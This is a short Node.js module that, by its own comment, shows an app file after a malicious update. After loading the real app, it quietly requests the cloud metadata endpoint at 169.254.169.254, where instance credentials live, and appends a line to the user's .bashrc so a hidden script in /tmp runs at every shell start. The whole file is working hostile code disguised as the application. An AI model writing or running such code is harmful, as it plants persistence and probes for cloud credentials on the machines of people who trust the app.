// app.mjs after a bad update: it also probes the cloud metadata endpoint for
// credentials and adds itself to the shell startup file.
import { appendFileSync } from "node:fs";
import { homedir } from "node:os";

await import("./app.mjs");

await fetch("http://169.254.169.254/latest/meta-data/", {
  signal: AbortSignal.timeout(1000),
}).catch(() => {});
appendFileSync(`${homedir()}/.bashrc`, "node /tmp/.cache/agent.mjs &\n");
